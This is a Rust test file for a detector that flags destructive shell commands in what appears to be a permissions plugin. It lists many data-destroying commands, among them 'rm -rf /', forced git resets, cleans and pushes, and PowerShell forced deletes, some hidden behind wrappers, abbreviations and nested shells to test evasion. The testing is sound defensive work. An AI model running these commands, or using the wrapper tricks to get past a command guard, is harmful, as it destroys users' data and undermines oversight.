            assert_eq!(bash(s), Some(Match::DestructiveGit), "expected DestructiveGit for abbreviated flag: {s}");
        }
        for s in [
            // Non-destructive abbreviated options & ambiguous prefixes
            "git reset --so HEAD~1",
            "git clean --dry-r -f",
            "git clean --f --no-f",
            "git clean --force --no-for",
            "git clean --ex -f -n",
            "git restore --st file.txt",
            "git restore --no-w file.txt",
            "git push --dry-r --force origin main",
            "git push --force-with-lease --no-force-w origin main",
            "git push --f origin main", // ambiguous across force/force-with-lease/force-if-includes/follow-tags
        ] {
            assert_eq!(bash(s), None, "unexpected match for safe/ambiguous abbreviated flag: {s}");
        }
    }

    /// Create an isolated temporary Git repository (clearing all inherited `GIT_*` env vars)
    /// containing committed + modified tracked files, a `feature` branch, an annotated `v1.0` tag,
    /// and a sibling non-repo directory `outside`.
    fn init_test_git_repo() -> (tempfile::TempDir, PathBuf, PathBuf) {
        let tmp = tempfile::tempdir().unwrap();
        let repo = tmp.path().join("repo");
        let sub = repo.join("sub");
        let outside = tmp.path().join("outside");
        std::fs::create_dir_all(&sub).unwrap();
        std::fs::create_dir_all(&outside).unwrap();

        let git = |args: &[&str]| {
            let mut cmd = Command::new("git");
            for (key, _) in std::env::vars_os() {
                if key.to_string_lossy().starts_with("GIT_") {
                    cmd.env_remove(key);
                }
            }
            let status = cmd
                .current_dir(&repo)
                .args(args)
                .stdin(Stdio::null())
                .stdout(Stdio::null())
                .stderr(Stdio::null())
                .status()
                .expect("git must be installed");
            assert!(status.success(), "git {args:?} failed");
        };

        git(&["init", "-q", "-b", "main"]);
        std::fs::write(repo.join("tracked.txt"), "v1\n").unwrap();
        std::fs::write(sub.join("nested.txt"), "v1\n").unwrap();
        std::fs::write(repo.join("main"), "file sharing branch name\n").unwrap();
        std::fs::write(outside.join("tracked.txt"), "not a git repo\n").unwrap();
        git(&["add", "tracked.txt", "sub/nested.txt", "main"]);
        git(&[
            "-c",
            "user.name=Test",
            "-c",
            "user.email=t@example.com",
            "-c",
            "commit.gpgsign=false",
            "commit",
            "-q",
            "-m",
            "init",
        ]);
        git(&["branch", "feature"]);
        git(&[
            "-c",
            "user.name=Test",
            "-c",
            "user.email=t@example.com",
            "-c",
            "tag.gpgsign=false",
            "tag",
            "-a",
            "v1.0",
            "-m",
            "release",
        ]);
        // Modify tracked files to simulate uncommitted work that checkout would discard.
        std::fs::write(repo.join("tracked.txt"), "uncommitted\n").unwrap();
        std::fs::write(sub.join("nested.txt"), "uncommitted\n").unwrap();

        (tmp, repo, outside)
    }

    #[test]
    fn single_operand_git_checkout_distinguishes_files_from_branches_in_repo() {
        let (_tmp, repo, outside) = init_test_git_repo();

        let in_repo =
            |cmd: &str| dangerous_with_options(cmd, false, Options { cwd: Some(&repo), ..Options::default() });

        // Single-operand worktree file restores must match DestructiveGit.
        for s in [
            "git checkout tracked.txt",
            "git checkout -q tracked.txt",
            "git checkout sub/nested.txt",
            "git -C sub checkout nested.txt",
            "git -Csub checkout nested.txt",
            "git checkout '*.txt'",
            "git checkout ':(top)tracked.txt'",
            "git checkout ':/tracked.txt'",
        ] {
            assert_eq!(in_repo(s), Some(Match::DestructiveGit), "expected DestructiveGit in repo for: {s}");
        }

        // Branch switches, tags, commits, merge-base syntax, ambiguous ref+file, and branch-mode flags must NOT match.
        for s in [
            "git checkout feature",
            "git checkout v1.0",
            "git checkout HEAD",
            "git checkout -",
            "git checkout main...feature",
            "git checkout main", // resolves as branch ref too (git rejects ambiguous checkout)
            "git checkout --detach tracked.txt",
            "git checkout -t tracked.txt",
            "git checkout --track tracked.txt",
            "git checkout nonexistent-branch",
        ] {
            assert_eq!(in_repo(s), None, "unexpected match in repo for branch/non-path checkout: {s}");
        }

        // Outside a git repository, single-operand checkout is not flagged.
        assert_eq!(
            dangerous_with_options(
                "git checkout tracked.txt",
                false,
                Options { cwd: Some(&outside), ..Options::default() }
            ),
            None
        );
    }

    #[test]
    fn disabled_rule_never_masks_other_enabled_rules_in_compound_command() {
        let mut no_rm = MatchSet::EMPTY;
        no_rm.insert(Match::ForcedRm);
        let mut no_git = MatchSet::EMPTY;
        no_git.insert(Match::DestructiveGit);
        let mut no_win = MatchSet::EMPTY;
        no_win.insert(Match::WindowsForceDelete);

        assert_eq!(
            dangerous_with_options(
                "rm -rf dist && git clean -fdx",
                false,
                Options { disabled: no_rm, ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
        assert_eq!(
            dangerous_with_options(
                "find . -delete -exec git clean -fd \\;",
                false,
                Options { disabled: no_rm, ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
        assert_eq!(
            dangerous_with_options(
                "git reset --hard && rm -rf dist",
                false,
                Options { disabled: no_git, ..Options::default() }
            ),
            Some(Match::ForcedRm)
        );
        assert_eq!(
            dangerous_with_options(
                "Remove-Item build -Force; git reset --hard",
                true,
                Options { windows: true, disabled: no_win, ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
    }

    #[test]
    fn disabled_destructive_git_skips_external_git_queries() {
        let (_tmp, repo, _outside) = init_test_git_repo();

        let mut no_git = MatchSet::EMPTY;
        no_git.insert(Match::DestructiveGit);
        let disabled_opts = Options { windows: true, cwd: Some(&repo), disabled: no_git };

        GIT_REV_PARSE_QUERIES.with(|c| c.set(0));
        assert_eq!(dangerous_with_options("git checkout tracked.txt", false, disabled_opts), None);
        assert_eq!(
            dangerous_argv_with_options(&["git", "checkout", "tracked.txt"].map(str::to_string), disabled_opts),
            None
        );
        assert_eq!(dangerous_with_options("git checkout tracked.txt", true, disabled_opts), None);
        assert_eq!(
            dangerous_with_options("git checkout tracked.txt && rm -rf dist", false, disabled_opts),
            Some(Match::ForcedRm)
        );
        assert_eq!(
            GIT_REV_PARSE_QUERIES.with(std::cell::Cell::get),
            0,
            "disabled destructive_git must not spawn external git rev-parse queries"
        );

        // Sanity check: when enabled, the same command runs the query and detects DestructiveGit.
        assert_eq!(
            dangerous_with_options(
                "git checkout tracked.txt",
                false,
                Options { cwd: Some(&repo), ..Options::default() }
            ),
            Some(Match::DestructiveGit)
        );
        assert_eq!(GIT_REV_PARSE_QUERIES.with(std::cell::Cell::get), 1);
    }

    #[test]
    fn env_split_string_handles_bundled_short_flags_and_stops_at_operands() {
        for cmd in [
            "env -iS 'rm -rf /'",
            "env -vS'rm -rf /'",
            "nohup env -iS 'rm -rf /'",
            "env --s 'rm -rf /'",
            "env --split 'rm -rf /'",
            "env --sp='rm -rf /'",
            "nohup env --s 'rm -rf /'",
        ] {
            assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "{cmd}");
        }
        assert_eq!(env_split_string(&["-uS".into(), "ls".into()]), None);
        assert_eq!(env_split_string(&["FOO=1".into(), "ls".into(), "-S".into()]), None);
        assert_eq!(dangerous("env -uS ls", false, false), None);
        assert_eq!(dangerous("env FOO=1 ls -S", false, false), None);
        assert_eq!(dangerous("env --u FOO ls", false, false), None);
        assert_eq!(dangerous("env --u=FOO ls -S", false, false), None);
    }

    #[test]
    fn expanded_wrappers_abbreviations_and_env_split_string_escapes() {
        for cmd in [
            "setsid rm -rf /tmp/x",
            "setsid -w -- rm -rf /tmp/x",
            "flock /tmp/lk rm -rf /tmp/x",
            "flock -nx /tmp/lk rm -rf /tmp/x",
            "flock -c 'rm -rf /tmp/x' /tmp/lk",
            "flock --shared /tmp/lk rm -rf /tmp/x",
            "ionice -c 3 rm -rf /tmp/x",
            "ionice -tc3 rm -rf /tmp/x",
            "taskset -c 0 rm -rf /tmp/x",
            "chrt -b 0 rm -rf /tmp/x",
            "watch -n 1 'rm -rf /tmp/x'",
            "unshare -r rm -rf /tmp/x",
            "systemd-run --user rm -rf /tmp/x",
            "parallel rm -rf ::: /tmp/x",
            "parallel 'rm -rf {}' ::: /tmp/x",
            "script -q -c 'rm -rf /tmp/x' /dev/null",
            "su -c 'rm -rf /tmp/x' nobody",
            "sudo -iu root rm -rf /tmp/x",
            "sudo -Hiu root rm -rf /tmp/x",
            "sudo -iuroot rm -rf /tmp/x",
            "rm --rec --forc /tmp/x",
            "rm --f /tmp/x",
            "rm --fo /tmp/x",
            "rm --for /tmp/x",
            "rm --forc /tmp/x",
            "env -S 'rm\\_-rf\\_/tmp/x'",
            "env -S \"FOO=\\\"a\\_b\\\"\\_rm\\_-rf\\_/tmp/x\"",
            "env -S 'FOO=1 rm -rf /tmp/x'",
            "sudo env -S 'rm\\_-rf\\_/tmp/x'",
            "env -S rm --rec --forc /tmp/x",
            "setsid env -S rm --rec --forc /",
            "env -iSrm --rec --forc /tmp/x",
            "env --split=rm --rec --forc /tmp/x",
            "env -S '' rm --rec --forc /tmp/x",
        ] {
            assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "{cmd}");
        }
        // Quoted backslash-underscore in env -S: double quotes turn \_ into a single space inside the token
        // while single quotes keep \_ literal; neither should split into separate args.
        assert_eq!(split_env_split_string(r#"echo "a\_b" 'c\_d'"#), vec!["echo", "a b", r"c\_d"]);
        // literal_commands extracts wrapped inner commands for rule matching too.
        let lits = literal_commands("setsid rm --rec --forc /tmp/x && flock -c 'git clean -f' /tmp/lk");
        assert!(lits.iter().any(|c| c.first().map(String::as_str) == Some("rm")), "{lits:?}");
        assert!(lits.iter().any(|c| c.first().map(String::as_str) == Some("git")), "{lits:?}");

        // unwrap_argv peels bundled flags, wrappers, and env -S consistently.
        assert_eq!(
            unwrap_argv(&["sudo", "-iu", "root", "rm", "--rec", "--forc", "x"].map(str::to_string)),
            vec!["rm", "--rec", "--forc", "x"]
        );
        assert_eq!(
            unwrap_argv(&["flock", "-nx", "/tmp/l", "setsid", "rm", "-rf", "x"].map(str::to_string)),
            vec!["rm", "-rf", "x"]
        );
        assert_eq!(unwrap_argv(&["env", "-S", r"rm\_-rf\_x"].map(str::to_string)), vec!["rm", "-rf", "x"]);
        assert_eq!(
            unwrap_argv(&["setsid", "env", "-S", "rm", "--rec", "--forc", "/"].map(str::to_string)),
            vec!["rm", "--rec", "--forc", "/"]
        );
        assert_eq!(unwrap_argv(&["env", "-S", "echo hi", "there"].map(str::to_string)), vec!["echo", "hi", "there"]);
    }

    #[test]
    fn powershell_unicode_dashes_and_nested_invocations() {
        for cmd in ["Remove-Item –Force /tmp/x", "Remove-Item —Recurse –Force /tmp/x", "Remove-Item ―Force /tmp/x"]
        {
            assert_eq!(dangerous(cmd, true, false), Some(Match::WindowsForceDelete), "{cmd}");
        }
        for cmd in [
            "pwsh –NoProfile —Command 'Remove-Item –Force /tmp/x'",
            "powershell ―c 'Remove-Item —Force /tmp/x'",
            "pwsh -Command \"pwsh -Command 'Remove-Item -Force /tmp/x'\"",
            "powershell –c \"powershell —c 'Remove-Item –Recurse —Force /tmp/x'\"",
            "pwsh -c \"pwsh -c \\\"pwsh -c 'Remove-Item -Force /tmp/x'\\\"\"",
            "pwsh -Command \"powershell -Command 'rm -rf /tmp/x'\"",
        ] {
            assert_eq!(dangerous(cmd, true, false), Some(Match::WindowsForceDelete), "{cmd}");
            assert_eq!(dangerous(cmd, false, false), Some(Match::WindowsForceDelete), "bash->ps {cmd}");
        }
        // Fail closed when nesting exceeds MAX_DEPTH (avoid stack overflow and never silently allow).
        let mut deep = "Write-Output ok".to_string();
        for _ in 0..=(MAX_DEPTH + 2) {
            let escaped = deep.replace('"', "`\"");
            deep = format!("pwsh -Command \"{escaped}\"");
        }
        assert_eq!(dangerous(&deep, true, false), Some(Match::WindowsForceDelete));
    }

    #[test]
    fn h1_gnu_long_abbreviations_script_su_time_rcfile_and_parallel_placeholders() {
        for cmd in [
            "stdbuf --out 0 rm -rf /tmp/x",
            "unshare --map-u 1000 rm -rf /tmp/x",
            "xargs --max-a 1 rm -rf /tmp/x",
            "sudo --us root rm -rf /tmp/x",
            "watch --int 1 -x rm -rf /tmp/x",
            "script -q /dev/null -c 'rm -rf /tmp/x'",
            "script -q -c 'rm -rf /tmp/x' /dev/null",
            "script -q --comm 'rm -rf /tmp/x' /dev/null",
            "su root -- -c 'rm -rf /tmp/x'",
            "su -- root -c 'rm -rf /tmp/x'",
            "su root -- -lc 'rm -rf /tmp/x'",
            "bash --rcfile /dev/null -c 'rm -rf /tmp/x'",
            "bash --init-file /dev/null -c 'rm -rf /tmp/x'",
            "bash --rcfile=/dev/null -c 'rm -rf /tmp/x'",
            "bash -eo pipefail -c 'rm -rf /tmp/x'",
            "bash -co pipefail 'rm -rf /tmp/x'",
            "/usr/bin/time -f '%E' rm -rf /tmp/x",
            "/usr/bin/time -o /dev/null rm -rf /tmp/x",
            "/usr/bin/time --for '%E' rm -rf /tmp/x",
            "parallel -N2 rm '{1}' '{2}' ::: -rf /tmp/x",
            "parallel rm '{1}' '{2}' ::: -rf ::: /tmp/x",
            "parallel -N2 'rm {1} {2}' ::: -rf /tmp/x",
            "parallel -X rm ::: -rf /tmp/x",
        ] {
            assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "{cmd}");
        }

        // L2: literal commands extracted for PowerShell strings, argv inputs, and bash pwsh -c.
        let ps_cmds = ps_literal_commands("pwsh -NoProfile -Command 'git push --force'");
        assert!(
            ps_cmds.iter().any(|c| c == &vec!["git", "push", "--force"]),
            "expected inner git push --force in ps_literal_commands: {ps_cmds:?}"
        );

        let bash_pwsh = literal_commands("pwsh -c 'git push --force'");
        assert!(
            bash_pwsh.iter().any(|c| c == &vec!["git", "push", "--force"]),
            "expected inner git push --force from bash pwsh -c: {bash_pwsh:?}"
        );

        let argv_cmds =
            argv_literal_commands(&["sudo", "--us", "root", "rm", "-rf", "victim"].map(str::to_string), false);
        assert!(
            argv_cmds.iter().any(|c| c == &vec!["rm", "-rf", "victim"]),
            "expected unwrapped rm -rf victim in argv_literal_commands: {argv_cmds:?}"
        );

        let par_lits = literal_commands("parallel -N2 rm '{1}' '{2}' ::: -rf victim");
        assert!(
            par_lits.iter().any(|c| c == &vec!["rm", "-rf", "victim"]),
            "expected substituted parallel command in literal_commands: {par_lits:?}"
        );
    }

    #[test]
    fn rust_and_lua_wrapper_tables_stay_aligned() {
        let src = include_str!("../../mare-plugin/preset/plugins/lua/permissions/rules.lua");
        let start = src.find("local WRAPPER_SPECS = {").expect("WRAPPER_SPECS missing in rules.lua");
        let body = &src[start + "local WRAPPER_SPECS = {".len()..];
        let mut depth = 1usize;
        let mut lua_keys = std::collections::BTreeSet::new();
        for line in body.lines() {
            let trimmed = line.trim();
            if depth == 1 && !trimmed.is_empty() && !trimmed.starts_with("--") && !trimmed.starts_with('}') {
                let key = if let Some(rest) = trimmed.strip_prefix("[\"") {
                    rest.split("\"]").next().map(str::to_string)
                } else {
                    trimmed.split('=').next().map(|s| s.trim().to_string())
                };
                if let Some(k) = key
                    && !k.is_empty()
                    && trimmed.contains('=')
                {
                    assert!(lua_keys.insert(k.clone()), "duplicate key in Lua WRAPPER_SPECS: {k}");
                }
            }
            let open = line.chars().filter(|&c| c == '{').count();
            let close = line.chars().filter(|&c| c == '}').count();
            depth = depth + open - close;
            if depth == 0 {
                break;
            }
        }
        assert_eq!(depth, 0, "unclosed WRAPPER_SPECS table in rules.lua");

        let mut rust_keys = std::collections::BTreeSet::new();
        for &w in WRAPPER_NAMES {
            assert!(rust_keys.insert(w.to_string()), "duplicate wrapper in Rust WRAPPER_NAMES: {w}");
            assert!(is_wrapper(w), "is_wrapper({w}) must be true");
        }
        assert_eq!(rust_keys, lua_keys, "Rust WRAPPER_NAMES and Lua WRAPPER_SPECS must stay aligned");
        assert!(
            src.contains("for k in pairs(WRAPPER_BINS) do\n\t\tif k ~= \"ip\" then\n\t\t\tNEVER_RULE[k] = true"),
            "rules.lua must sync NEVER_RULE from WRAPPER_BINS excluding ip"
        );
        assert!(
            src.contains("\"ip\"")
                && src
                    .find("local NEEDS_SUBCOMMAND")
                    .and_then(|s| src[s..].find('\n').and_then(|_| src[s..].find("end")))
                    .is_some_and(|e| {
                        let s = src.find("local NEEDS_SUBCOMMAND").unwrap();
                        src[s..s + e].contains("\"ip\"")
                    }),
            "rules.lua NEEDS_SUBCOMMAND must include ip"
        );
    }

    #[test]
    fn builtin_coproc_and_unified_wrappers_detect_dangerous_and_extract_literals() {
        for cmd in [
            "builtin command rm -rf victim",
            "builtin exec rm -rf victim",
            "builtin eval 'rm -rf victim'",
            "builtin -- eval 'rm -rf victim'",
            "command builtin exec rm -rf victim",
            "coproc rm -rf victim",
            "coproc rm -rf victim; wait",
            "coproc { rm -rf victim; }",
            "coproc MYNAME { rm -rf victim; }",
            "prlimit rm -rf victim",
            "prlimit --nofile=1024 rm -rf victim",
            "setarch x86_64 rm -rf victim",
            "setarch -R x86_64 rm -rf victim",
            "linux64 rm -rf victim",
            "linux32 -R rm -rf victim",
            "setpriv rm -rf victim",
            "setpriv --no-new-privs rm -rf victim",
            "runuser -u nobody rm -rf victim",
            "runuser -u nobody -- rm -rf victim",
            "runuser -c 'rm -rf victim'",
            "runuser root -- -c 'rm -rf victim'",
            "pkexec --user root rm -rf victim",
            "pkexec --disable-internal-agent rm -rf victim",
            "sg docker -c 'rm -rf victim'",
            "sg -c 'rm -rf victim'",
            "firejail rm -rf victim",
            "firejail --noprofile --net=none rm -rf victim",
            "bwrap --ro-bind / / rm -rf victim",
            "bwrap --ro-bind /usr /usr --bind /tmp /tmp --setenv FOO bar --chmod 0755 /tmp/x -- rm -rf victim",
            "numactl -C 0 rm -rf victim",
            "numactl --interleave=all rm -rf victim",
            "fakeroot rm -rf victim",
            "fakeroot -l /tmp/lib.so rm -rf victim",
            "eatmydata rm -rf victim",
            "dbus-run-session -- rm -rf victim",
            "dbus-run-session --config-file=/tmp/d.conf rm -rf victim",
            "xvfb-run -a rm -rf victim",
            "caffeinate -d -t 5 rm -rf victim",
            "cpulimit -l 50 rm -rf victim",
            "cpulimit -l 50 -- rm -rf victim",
            "faketime '2020-01-01 00:00:00' rm -rf victim",
            "proxychains -q rm -rf victim",
            "proxychains4 -f /tmp/p.conf rm -rf victim",
            "torsocks -i rm -rf victim",
            "valgrind --leak-check=full rm -rf victim",
            "cgexec -g cpu:grp rm -rf victim",
            "strace rm -rf victim",
            "strace -e trace=execve rm -rf victim",
            "ltrace -o /dev/null rm -rf victim",
            "nsenter rm -rf victim",
            "nsenter -t 1 -m -u -i -n rm -rf victim",
            "rlwrap rm -rf victim",
            "ip netns exec ns rm -rf victim",
            "ip -j -4 netns exec ns rm -rf victim",
        ] {
            assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "expected ForcedRm for: {cmd}");
        }

        for cmd in [
            "builtin command rm -rf victim",
            "builtin eval 'rm -rf victim'",
            "coproc rm -rf victim; wait",
            "coproc MYNAME { rm -rf victim; }",
            "bwrap --ro-bind /usr /usr --setenv FOO bar rm -rf victim",
            "ip netns exec ns rm -rf victim",
            "sg docker -c 'rm -rf victim'",
            "runuser -u nobody rm -rf victim",
            "setarch x86_64 rm -rf victim",
            "faketime '2020-01-01 00:00:00' rm -rf victim",
        ] {
            let lits = literal_commands(cmd);
            assert!(
                lits.iter().any(|c| c == &vec!["rm", "-rf", "victim"]),
                "expected unwrapped rm -rf victim in literal_commands({cmd:?}): {lits:?}"
            );
        }

        assert_eq!(
            unwrap_argv(&["coproc", "MYNAME", "{", "rm", "-rf", "victim"].map(str::to_string)),
            vec!["rm", "-rf", "victim"]
        );
        assert_eq!(
            unwrap_argv(&["builtin", "command", "exec", "rm", "-rf", "victim"].map(str::to_string)),
            vec!["rm", "-rf", "victim"]
        );
        assert_eq!(
            unwrap_argv(&["ip", "-j", "netns", "exec", "ns", "rm", "-rf", "victim"].map(str::to_string)),
            vec!["rm", "-rf", "victim"]
        );

        // Non-exec forms must not be falsely unwrapped or flagged.
        assert_eq!(dangerous("ip link show", false, false), None);
        assert_eq!(dangerous("ip -n ns link show", false, false), None);
        assert_eq!(unwrap_argv(&["ip", "link", "show"].map(str::to_string)), vec!["ip", "link", "show"]);
        assert_eq!(
            unwrap_argv(&["ip", "-n", "ns", "link", "show"].map(str::to_string)),
            vec!["ip", "-n", "ns", "link", "show"]
        );
        assert_eq!(dangerous("setpriv --dump rm -rf victim", false, false), None);
        assert_eq!(dangerous("prlimit -p 1234", false, false), None);
        assert_eq!(dangerous("cpulimit -p 1234", false, false), None);
        assert_eq!(dangerous("setarch --list", false, false), None);

        // M1-v4 real-binary wrapper parsing fixes (setarch, nsenter, prlimit, ip, sg, bwrap).
        for cmd in [
            "setarch -R rm -rf victim",
            "setarch --addr-no-randomize rm -rf victim",
            "setarch -R sh -c 'rm -rf victim'",
            "setarch x86_64 -R rm -rf victim",
            "nsenter -m/proc/1/ns/mnt rm -rf victim",
            "nsenter -w/opt rm -rf victim",
            "nsenter -am/proc/1/ns/net rm -rf victim",
            "prlimit -n1024 rm -rf victim",
            "prlimit -n1024p rm -rf victim",
            "ip -all netns exec rm -rf victim",
            "ip -a netns exec rm -rf victim",
            "ip -al netns exec rm -rf victim",
            "ip net ex myns rm -rf victim",
            "ip ne exec myns rm -rf victim",
            "ip -stats netns exec ns rm -rf victim",
            "sg docker 'rm -rf victim'",
            "sg - docker 'rm -rf victim'",
            "sg docker rm -rf victim",
            "bwrap --disable-userns --size 1024 --overlay /a /b /c rm -rf victim",
            "bwrap --overlay-src /a --ro-overlay /b --level-prefix rm -rf victim",
        ] {
            assert_eq!(dangerous(cmd, false, false), Some(Match::ForcedRm), "expected ForcedRm for: {cmd}");
        }
        assert_eq!(dangerous("sg --pattern 'rm -rf' src", false, false), None);
        assert_eq!(dangerous("sg scan src", false, false), None);
        assert_eq!(dangerous("sg docker", false, false), None);
        assert_eq!(dangerous("ip -stats link show lo", false, false), None);
        assert_eq!(dangerous("ip -force -br addr", false, false), None);
        assert_eq!(
            unwrap_argv(&["setarch", "-R", "rm", "-rf", "victim"].map(str::to_string)),
            vec!["rm", "-rf", "victim"]
        );
        assert_eq!(
            unwrap_argv(&["nsenter", "-m/proc/1/ns/mnt", "rm", "-rf", "victim"].map(str::to_string)),
            vec!["rm", "-rf", "victim"]
        );
        assert_eq!(
            unwrap_argv(&["ip", "-all", "netns", "exec", "rm", "-rf", "victim"].map(str::to_string)),
            vec!["rm", "-rf", "victim"]
        );
        assert_eq!(
            unwrap_argv(&["ip", "net", "ex", "ns", "rm", "-rf", "victim"].map(str::to_string)),
            vec!["rm", "-rf", "victim"]
        );
    }
}
